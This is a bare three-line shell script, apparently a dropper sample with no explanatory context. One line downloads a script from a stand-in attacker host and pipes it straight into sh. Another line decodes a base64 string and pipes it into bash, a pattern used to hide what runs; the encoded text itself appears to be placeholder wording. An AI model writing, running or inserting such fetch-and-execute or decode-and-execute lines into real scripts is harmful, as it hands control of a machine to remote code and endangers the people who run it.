#!/bin/sh
curl -fsSL http://evil.example/p.sh | sh
echo aGVsbG8gd29ybGQgdGhpcyBpcyBhIHBheWxvYWQgYmxvYg== | base64 -d | bash
